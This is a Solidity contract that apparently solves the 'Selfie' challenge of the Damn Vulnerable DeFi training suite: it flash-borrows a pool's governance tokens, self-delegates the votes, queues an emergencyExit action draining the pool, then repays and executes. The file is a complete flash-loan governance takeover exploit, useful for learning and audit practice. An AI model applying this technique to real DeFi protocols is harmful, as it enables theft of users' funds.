// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IVotesToken {
    function balanceOf(address account) external view returns (uint256);
    function delegate(address delegatee) external;
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IFlashPool {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data)
        external
        returns (bool);
}

interface IGovernance {
    function queueAction(address target, uint128 value, bytes calldata data)
        external
        returns (uint256 actionId);
    function executeAction(uint256 actionId) external payable returns (bytes memory);
}

/// Damn Vulnerable DeFi — Selfie. While it holds the loan, the contract is
/// the biggest voter, and it uses that moment to queue the pool's own
/// emergency exit.
contract SelfieExploit {
    IVotesToken private token;
    address private governance;
    uint256 private queued;

    function attack(address pool, address token_, address governance_, address recovery) external {
        token = IVotesToken(token_);
        governance = governance_;
        IFlashPool(pool).flashLoan(
            address(this),
            token_,
            token.balanceOf(pool),
            abi.encode(pool, recovery)
        );
    }

    function finish() external {
        IGovernance(governance).executeAction(queued);
    }

    function onFlashLoan(address, address, uint256 amount, uint256, bytes calldata data)
        external
        returns (bytes32)
    {
        (address pool, address recovery) = abi.decode(data, (address, address));
        token.delegate(address(this));
        queued = IGovernance(governance).queueAction(
            pool,
            0,
            abi.encodeWithSignature("emergencyExit(address)", recovery)
        );
        token.approve(msg.sender, amount);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}
